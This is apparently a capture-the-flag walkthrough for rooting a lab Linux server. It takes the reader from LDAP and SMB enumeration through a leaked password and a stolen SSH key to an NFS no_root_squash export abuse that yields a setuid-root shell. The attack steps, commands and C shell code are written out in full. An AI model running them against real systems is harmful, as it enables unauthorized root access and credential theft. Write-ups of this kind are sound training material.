# Walnut.local – Root Compromise Walkthrough

## Objective

You have been assigned a penetration test on a critical Linux server in the client's environment. The primary objective is to gain root-level access to this system to demonstrate maximum impact from the engagement.

_Initial Access_
The client has provided you with credentials for an "Assumed Breach" scenario.

```
username: larryburns
password: IloveMontgommery!
Host: walnut.local
```

## 1. Recon

```bash
nmap -Pn -p- --min-rate 1000 -T4 10.0.20.253


# Result:
Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-12-14 14:33 EAT
Warning: 10.0.20.253 giving up on port because retransmission cap hit (6).
Nmap scan report for 10.0.20.253
Host is up (0.26s latency).
Not shown: 65509 closed tcp ports (conn-refused)
PORT      STATE    SERVICE
22/tcp    open     ssh
111/tcp   open     rpcbind
139/tcp   open     netbios-ssn
389/tcp   open     ldap
418/tcp   filtered hyper-g
445/tcp   open     microsoft-ds
2049/tcp  open     nfs
2996/tcp  filtered vsixml
4795/tcp  filtered unknown
4885/tcp  filtered abbs
19847/tcp filtered unknown
23022/tcp filtered unknown
23096/tcp filtered unknown
29112/tcp filtered unknown
36044/tcp filtered unknown
38621/tcp open     unknown
40375/tcp open     unknown
40714/tcp filtered unknown
42210/tcp filtered unknown
42891/tcp open     unknown
43818/tcp filtered unknown
43883/tcp filtered unknown
44249/tcp open     unknown
51776/tcp filtered unknown
57283/tcp open     unknown
60303/tcp filtered unknown

Nmap done: 1 IP address (1 host up) scanned in 83.86 seconds

```

Found: SSH, rpcbind, SMB, LDAP, NFS.

## 2. Anonymous enumeration

```bash
python3 enum4linux-ng.py -A 10.0.20.253
```

```bash
# Result

ENUM4LINUX - next generation (v1.3.10)

==========================
| Target Information |
==========================
[*] Target ........... 10.0.20.253
[*] Username ......... ''
[*] Random Username .. 'uvhgsilw'
[*] Password ......... ''
[*] Timeout .......... 10 second(s)

====================================
| Listener Scan on 10.0.20.253 |
====================================
[*] Checking LDAP
[+] LDAP is accessible on 389/tcp
[*] Checking LDAPS
[-] Could not connect to LDAPS on 636/tcp: connection refused
[*] Checking SMB
[+] SMB is accessible on 445/tcp
[*] Checking SMB over NetBIOS
[+] SMB over NetBIOS is accessible on 139/tcp

===================================================
| Domain Information via LDAP for 10.0.20.253 |
===================================================
[*] Trying LDAP
[-] LDAP connect error: automatic bind not successful - inappropriateAuthentication

==========================================================
| NetBIOS Names and Workgroup/Domain for 10.0.20.253 |
==========================================================
[+] Got domain/workgroup name: WORKGROUP
[+] Full NetBIOS names information:

- WALNUT <00> - B <ACTIVE> Workstation Service
- WALNUT <03> - B <ACTIVE> Messenger Service
- WALNUT <20> - B <ACTIVE> File Server Service
- ..**MSBROWSE**. <01> - <GROUP> B <ACTIVE> Master Browser
- WORKGROUP <00> - <GROUP> B <ACTIVE> Domain/Workgroup Name
- WORKGROUP <1d> - B <ACTIVE> Master Browser
- WORKGROUP <1e> - <GROUP> B <ACTIVE> Browser Service Elections
- MAC Address = 00-00-00-00-00-00

========================================
| SMB Dialect Check on 10.0.20.253 |
========================================
[*] Trying on 445/tcp
[+] Supported dialects and settings:
Supported dialects:
SMB 1.0: false
SMB 2.0.2: true
SMB 2.1: true
SMB 3.0: true
SMB 3.1.1: true
Preferred dialect: SMB 3.1.1
SMB1 only: false
SMB signing required: true

==========================================================
| Domain Information via SMB session for 10.0.20.253 |
==========================================================
[*] Enumerating via unauthenticated SMB session on 445/tcp
[+] Found domain information via SMB
NetBIOS computer name: WALNUT
NetBIOS domain name: ''
DNS domain: local
FQDN: walnut.local
Derived membership: workgroup member
Derived domain: unknown

========================================
| RPC Session Check on 10.0.20.253 |
========================================
[*] Check for anonymous access (null session)
[+] Server allows authentication via username '' and password ''
[*] Check for guest access
[+] Server allows authentication via username 'uvhgsilw' and password ''
[H] Rerunning enumeration with user 'uvhgsilw' might give more results

==================================================
| Domain Information via RPC for 10.0.20.253 |
==================================================
[+] Domain: WORKGROUP
[+] Domain SID: NULL SID
[+] Membership: workgroup member

==============================================
| OS Information via RPC for 10.0.20.253 |
==============================================
[*] Enumerating via unauthenticated SMB session on 445/tcp
[+] Found OS information via SMB
[*] Enumerating via 'srvinfo'
[+] Found OS information via 'srvinfo'
[+] After merging OS information we have the following result:
OS: Linux/Unix
OS version: '6.1'
OS release: ''
OS build: '0'
Native OS: not supported
Native LAN manager: not supported
Platform id: '500'
Server type: '0x809a03'
Server type string: Wk Sv PrQ Unx NT SNT walnut server (Samba, Ubuntu)

====================================
| Users via RPC on 10.0.20.253 |
====================================
[*] Enumerating users via 'querydispinfo'
[+] Found 1 user(s) via 'querydispinfo'
[*] Enumerating users via 'enumdomusers'
[+] Found 1 user(s) via 'enumdomusers'
[+] After merging user results we have 1 user(s) total:
'1000':
username: automation
name: ''
acb: '0x00000010'
description: ''

=====================================
| Groups via RPC on 10.0.20.253 |
=====================================
[*] Enumerating local groups
[+] Found 0 group(s) via 'enumalsgroups domain'
[*] Enumerating builtin groups
[+] Found 0 group(s) via 'enumalsgroups builtin'
[*] Enumerating domain groups
[+] Found 0 group(s) via 'enumdomgroups'

=====================================
| Shares via RPC on 10.0.20.253 |
=====================================
[*] Enumerating shares
[+] Found 3 share(s):
IPC$:
  comment: IPC Service (walnut server (Samba, Ubuntu))
  type: IPC
automation:
  comment: automation share
  type: Disk
print$:
comment: Printer Drivers
type: Disk
[*] Testing share IPC$
[+] Mapping: OK, Listing: NOT SUPPORTED
[*] Testing share automation
[+] Mapping: DENIED, Listing: N/A
[*] Testing share print$
[+] Mapping: DENIED, Listing: N/A

========================================
| Policies via RPC for 10.0.20.253 |
========================================
[*] Trying port 445/tcp
[+] Found policy:
Domain password information:
Password history length: None
Minimum password length: 5
Minimum password age: none
Maximum password age: 49710 days (136 years) 6 hours 21 minutes
Password properties:

- DOMAIN_PASSWORD_COMPLEX: false
- DOMAIN_PASSWORD_NO_ANON_CHANGE: false
- DOMAIN_PASSWORD_NO_CLEAR_CHANGE: false
- DOMAIN_PASSWORD_LOCKOUT_ADMINS: false
- DOMAIN_PASSWORD_PASSWORD_STORE_CLEARTEXT: false
- DOMAIN_PASSWORD_REFUSE_PASSWORD_CHANGE: false
  Domain lockout information:
  Lockout observation window: 30 minutes
  Lockout duration: 30 minutes
  Lockout threshold: None
  Domain logoff information:
  Force logoff time: 49710 days (136 years) 6 hours 21 minutes

========================================
| Printers via RPC for 10.0.20.253 |
========================================
[+] No printers returned (this is not an error)

Completed after 64.82 seconds

```

Revealed a valid Samba/RPC username: `automation`.

## 3. LDAP enumeration — use leaked user credentials provided

Anonymous bind using the correct base DN:

```bash
ldapsearch -x -H ldap://10.0.20.253 -D 'uid=larryburns,ou=people,dc=walnut,dc=local' -w 'IloveMontgommery!' -b 'dc=walnut,dc=local'
```

```bash
# Result:

# extended LDIF
#
# LDAPv3
# base <dc=walnut,dc=local> with scope subtree
# filter: (objectclass=*)
# requesting: ALL
#

# walnut.local
dn: dc=walnut,dc=local
objectClass: top
objectClass: dcObject
objectClass: organization
o: Kurumi inc
dc: walnut

# Groups, walnut.local
dn: ou=Groups,dc=walnut,dc=local
objectClass: organizationalUnit
ou: Groups

# People, walnut.local
dn: ou=People,dc=walnut,dc=local
objectClass: organizationalUnit
ou: People

# automation, Groups, walnut.local
dn: cn=automation,ou=Groups,dc=walnut,dc=local
objectClass: posixGroup
cn: miners
cn: automation
gidNumber: 7789
memberUid: automation

# briangeoff, Groups, walnut.local
dn: cn=briangeoff,ou=Groups,dc=walnut,dc=local
objectClass: posixGroup
cn: miners
cn: briangeoff
gidNumber: 1000
memberUid: briangeoff

# larryburns, Groups, walnut.local
dn: cn=larryburns,ou=Groups,dc=walnut,dc=local
objectClass: posixGroup
cn: miners
cn: larryburns
gidNumber: 1001
memberUid: larryburns

# automation, People, walnut.local
dn: uid=automation,ou=People,dc=walnut,dc=local
objectClass: inetOrgPerson
objectClass: posixAccount
objectClass: shadowAccount
uid: automation
sn: automation
givenName: automation
cn: automation
displayName: automation
uidNumber: 7789
gidNumber: 7789
gecos: automation
loginShell: /bin/bash
homeDirectory: /home/automation
description: old pw asdh023incasdahff9 please change pw on all servers

# briangeoff, People, walnut.local
dn: uid=briangeoff,ou=People,dc=walnut,dc=local
objectClass: inetOrgPerson
objectClass: posixAccount
objectClass: shadowAccount
uid: briangeoff
sn: Geoff
givenName: Brian
cn: briangeoff
displayName: briangeoff
uidNumber: 1000
gidNumber: 1000
gecos: Brian Geoff
loginShell: /bin/bash
homeDirectory: /home/briangeoff

# larryburns, People, walnut.local
dn: uid=larryburns,ou=People,dc=walnut,dc=local
objectClass: inetOrgPerson
objectClass: posixAccount
objectClass: shadowAccount
uid: larryburns
sn: Burns
givenName: Larry
cn: larryburns
displayName: larryburns
uidNumber: 1001
gidNumber: 1001
gecos: Larry Burns
loginShell: /bin/bash
homeDirectory: /home/larryburns
userPassword:: e1NTSEF9amdUN0V4SEtocDVDQm92clBaYzhMYkJiNXVwK1JNcUI=

# search result
search: 2
result: 0 Success

# numResponses: 10
# numEntries: 9

```

### The `automation` user's LDAP entry contained:

```
description: old pw asdh023incasdahff9 please change pw on all servers
```

The "old" password had never actually been rotated.

## 4. SMB access as `automation`

```bash
nxc smb 10.0.20.253 -u automation -p 'asdh023incasdahff9' --shares
```

```bash
# Result

SMB         10.0.20.253     445    WALNUT           [*] Unix - Samba (name:WALNUT) (domain:local) (signing:False) (SMBv1:False) (Null Auth:True)
SMB         10.0.20.253     445    WALNUT           [+] local\automation:asdh023incasdahff9
SMB         10.0.20.253     445    WALNUT           [*] Enumerated shares
SMB         10.0.20.253     445    WALNUT           Share           Permissions     Type       Remark
SMB         10.0.20.253     445    WALNUT           -----           -----------     ----       ------
SMB         10.0.20.253     445    WALNUT           print$          READ            DISKTREE   Printer Drivers
SMB         10.0.20.253     445    WALNUT           automation      READ,WRITE      DISKTREE   automation share
SMB         10.0.20.253     445    WALNUT           IPC$                            IPC        IPC Service (walnut server (Samba, Ubuntu))

```

Confirmed valid creds with **READ,WRITE** on the `automation` share.

## 5. Spider the share and pull the SSH key

```bash
nxc smb 10.0.20.253 -u automation -p 'asdh023incasdahff9' -M spider_plus -o DOWNLOAD=TRUE
```

```bash

# Result

SMB         10.0.20.253     445    WALNUT           [*] Unix - Samba (name:WALNUT) (domain:local) (signing:False) (SMBv1:False) (Null Auth:True)
SMB         10.0.20.253     445    WALNUT           [+] local\automation:asdh023incasdahff9
SPIDER_PLUS 10.0.20.253     445    WALNUT           [*] Started module spidering_plus with the following options:
SPIDER_PLUS 10.0.20.253     445    WALNUT           [*]  DOWNLOAD_FLAG: True
SPIDER_PLUS 10.0.20.253     445    WALNUT           [*]     STATS_FLAG: True
SPIDER_PLUS 10.0.20.253     445    WALNUT           [*] EXCLUDE_FILTER: ['print$', 'ipc$']
SPIDER_PLUS 10.0.20.253     445    WALNUT           [*]   EXCLUDE_EXTS: ['ico', 'lnk']
SPIDER_PLUS 10.0.20.253     445    WALNUT           [*]  MAX_FILE_SIZE: 50 KB
SPIDER_PLUS 10.0.20.253     445    WALNUT           [*]  OUTPUT_FOLDER: /home/maomao/.nxc/modules/nxc_spider_plus
SMB         10.0.20.253     445    WALNUT           [*] Enumerated shares
SMB         10.0.20.253     445    WALNUT           Share           Permissions     Type       Remark
SMB         10.0.20.253     445    WALNUT           -----           -----------     ----       ------
SMB         10.0.20.253     445    WALNUT           print$          READ            DISKTREE   Printer Drivers
SMB         10.0.20.253     445    WALNUT           automation      READ,WRITE      DISKTREE   automation share
SMB         10.0.20.253     445    WALNUT           IPC$                            IPC        IPC Service (walnut server (Samba, Ubuntu))
SPIDER_PLUS 10.0.20.253     445    WALNUT           [+] Saved share-file metadata to "/home/maomao/.nxc/modules/nxc_spider_plus/10.0.20.253.json".
SPIDER_PLUS 10.0.20.253     445    WALNUT           [*] SMB Shares:           3 (print$, automation, IPC$)
SPIDER_PLUS 10.0.20.253     445    WALNUT           [*] SMB Readable Shares:  2 (print$, automation)
SPIDER_PLUS 10.0.20.253     445    WALNUT           [*] SMB Writable Shares:  1 (automation)
SPIDER_PLUS 10.0.20.253     445    WALNUT           [*] SMB Filtered Shares:  1
SPIDER_PLUS 10.0.20.253     445    WALNUT           [*] Total folders found:  5
SPIDER_PLUS 10.0.20.253     445    WALNUT           [*] Total files found:    18
SPIDER_PLUS 10.0.20.253     445    WALNUT           [*] File size average:    908.06 B
SPIDER_PLUS 10.0.20.253     445    WALNUT           [*] File size min:        0 B
SPIDER_PLUS 10.0.20.253     445    WALNUT           [*] File size max:        11.54 KB
SPIDER_PLUS 10.0.20.253     445    WALNUT           [*] File unique exts:     6 (txt, legal-displayed, pub, bak, sh, log)
SPIDER_PLUS 10.0.20.253     445    WALNUT           [*] Downloads successful: 1
SPIDER_PLUS 10.0.20.253     445    WALNUT           [*] Unmodified files:     17
SPIDER_PLUS 10.0.20.253     445    WALNUT           [*] Updated files:        1
SPIDER_PLUS 10.0.20.253     445    WALNUT           [+] All files processed successfully.

```

### Downloaded files included `.ssh/id_rsa` for the `automation` user.

```bash
cp ~/.nxc/modules/nxc_spider_plus/10.0.20.253/automation/.ssh/id_rsa .
chmod 600 id_rsa

```

### SSH connect

```bash
$ ssh -i id_rsa automation@10.0.20.253

# Result
Welcome to Ubuntu 24.04.4 LTS (GNU/Linux 6.8.0-138-generic x86_64)

 * Documentation:  https://help.ubuntu.com
 * Management:     https://landscape.canonical.com
 * Support:        https://ubuntu.com/pro
Last login: Sat Dec 12 12:28:53 2026 from 10.0.0.247
automation@walnut:~$

```

> Shell access as `automation` (uid 7789).

```bash
automation@walnut:~$ id
uid=7789(automation) gid=7789(automation) groups=7789(automation)

```

## 6: Found user flag

```bash
automation@walnut:~$ ls
scripts  user.txt
automation@walnut:~$ cat user.txt
c3dcdda3950b1eca68477ce65da82392 <----------

```

> **User flag:** `c3dcdda3950b1eca68477ce65da82392`

## 7. Found the job-secret scheme

```bash
automation@walnut:~$ cd scripts/
automation@walnut:~/scripts$ ls
logs  runScript.sh
automation@walnut:~/scripts$ cat runScript.sh
#!/bin/bash

PARM1="$1"
PARM2=`echo -n "$1" | md5sum | cut -d' ' -f 1`
PARM3="$2"
DATE=`date +%d.%m.%Y-%Hh%m.%S`

su - "$PARM1" -c "$PARM3" < /home/automation/.hidden/"$PARM2" > /home/automation/scripts/logs/"$1"-"$DATE".log


```

### Each "localjobN" account's password was stored in a file named by `md5sum` of the username.

> Perform username-to-hash mapping: This tells you which filename belongs to which username.

```bash
for u in localjob1 localjob2 localjob3 localjob4; do
  echo "$(echo -n $u | md5sum | cut -d' ' -f1) $u"
done

# output

4f378611beed879f4f62a43ac18452a9 localjob1
af5f60ab1fe78c4a34e37c9cb4cc58b8 localjob2
b4d2ab0ea77f3306355ac7b2bcfcd614 localjob3
b410af005ed0c033fd5e89720fdf2d57 localjob4
```

> check the credentials or locally stored plaintext credentials in `~/.hidden`

```bash
cat ~/.hidden/*

# output

brYfZknjTirtrPgM8V65
cKvFZVPbrxEqCkCLPM70
Q8NPUgCvuBQ636tzFBh3
vyZzRcreRGDjbq9t19Tb

```

> in `~/.hidden` has a .bak file which is a `backup credential file`

```bash
for user in localjob1 localjob2 localjob3 localjob4; do
    hash=$(printf '%s' "$user" | md5sum | awk '{print $1}')

    for file in "$HOME/.hidden/$hash" "$HOME/.hidden/$hash.bak"; do
        if [ -s "$file" ]; then
            printf '%-12s %s\n' "$user" "$(cat "$file")"
            break
        fi
    done
done

# output
localjob1    brYfZknjTirtrPgM8V65
localjob2    cKvFZVPbrxEqCkCLPM70
localjob3    vyZzRcreRGDjbq9t19Tb
localjob4    Q8NPUgCvuBQ636tzFBh3
```

> `getfacl /etc/exports` showed `localjob3` had an explicit write ACL on that file — the target account.

```bash
automation@walnut:~/scripts$ getfacl /etc/exports

# output
getfacl: Removing leading '/' from absolute path names
# file: etc/exports
# owner: root
# group: root
user::rw-
user:localjob3:rw-
group::r--
mask::rw-
other::r--


```

## 8. Escalate to localjob3

```bash
automation@walnut:~/scripts$ su - localjob3
Password:
localjob3@walnut:~$

```

## 9. Abuse the exports ACL + sudo rule to get root

```bash
localjob3@walnut:~$ sudo -l
Matching Defaults entries for localjob3 on walnut:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin,
    use_pty

User localjob3 may run the following commands on walnut:
    (ALL) NOPASSWD: /usr/bin/systemctl restart nfs-kernel-server.service
```

> On the target:

```bash
echo '/ *(rw,sync,no_root_squash,no_subtree_check)' >> /etc/exports
sudo /usr/bin/systemctl restart nfs-kernel-server.service
```

> On the attacker box:

```bash
sudo mkdir -p /mnt/target-nfs
sudo mount -t nfs -o vers=3 10.0.20.253:/ /mnt/target-nfs

cat << 'EOF' > /mnt/target-nfs/tmp/rootshell.c
int main() {
    setuid(0);
    setgid(0);
    system("/bin/bash -p");
    return 0;
}
EOF
sudo gcc /mnt/target-nfs/tmp/rootshell.c -o /mnt/target-nfs/tmp/rootshell
sudo chmod 4755 /mnt/target-nfs/tmp/rootshell
```

> Back on the target:

```bash
/tmp/rootshell
id        # uid=0(root)
cat /root/root.txt
```

**Root flag:** `f42a447b64f431b99d7fe59f65f71bc7`

## 9. Cleanup

```bash
cp /tmp/exports.bak /etc/exports
systemctl restart nfs-kernel-server.service
rm -f /tmp/rootshell /tmp/rootshell.c
```

```bash
sudo umount /mnt/target-nfs
```

You can verify the clean via `cat /var/lib/nfs/etab` (should show empty) and `showmount -e 10.0.20.253` (should show no exports).
